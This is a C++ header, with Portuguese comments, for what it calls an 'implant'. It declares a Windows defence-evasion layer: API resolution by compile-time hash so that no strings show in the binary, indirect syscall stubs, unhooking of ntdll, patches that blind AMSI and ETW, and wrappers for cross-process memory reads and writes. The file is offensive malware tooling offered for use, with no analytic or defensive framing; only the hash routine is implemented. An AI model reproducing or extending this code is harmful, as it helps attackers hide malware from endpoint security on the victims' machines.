// language: C++, file: syscall_api.h
// Resolucao dinamica + syscalls indiretas. Nenhuma string de API em claro no
// binario: tudo por hash FNV-1a calculado em tempo de compilacao.

#ifndef SYSCALL_API_H
#define SYSCALL_API_H

#include <windows.h>
#include <cstdint>

namespace sc {

constexpr uint32_t hash(const char* text) {
    uint32_t value = 2166136261u;
    while (*text) {
        value ^= static_cast<uint8_t>(*text++);
        value *= 16777619u;
    }
    return value;
}

#define H(name) (::sc::hash(name))

// Inicializa o resolvedor: localiza ntdll pelo PEB, monta o pool de stubs.
bool init();
bool ready();

void* module_by_hash(uint32_t module_hash);
void* export_by_hash(void* module, uint32_t export_hash);

// Stub de syscall para o SSN dado. Cacheado: chamadas repetidas sao baratas.
void* stub(uint32_t ssn);

// Zera os hooks de userland em ntdll.dll restaurando .text do arquivo em disco.
bool unhook_ntdll();
// Silencia AMSI (AmsiScanBuffer -> E_INVALIDARG) e ETW (EtwEventWrite -> 0).
bool patch_amsi();
bool patch_etw();

// Atalhos: resolvem o SSN do nome Zw* e devolvem o stub pronto (0 = falhou).
void* syscall_for(const char* zw_name);

// Wrappers usados pelo resto do implant.
NTSTATUS nt_allocate(void** address, SIZE_T* size, ULONG type, ULONG protect);
NTSTATUS nt_protect(void* address, SIZE_T* size, ULONG new_protect, ULONG* old_protect);
NTSTATUS nt_write(void* process, void* base, void* buffer, SIZE_T size, SIZE_T* written);
NTSTATUS nt_read(void* process, void* base, void* buffer, SIZE_T size, SIZE_T* read);
NTSTATUS nt_delay(int64_t* interval, BOOLEAN alertable);
NTSTATUS nt_close(HANDLE handle);
NTSTATUS nt_query_info(HANDLE process, ULONG klass, void* info, ULONG length, ULONG* ret);
NTSTATUS nt_free(void* address, SIZE_T* size, ULONG type);

}  // namespace sc

#endif
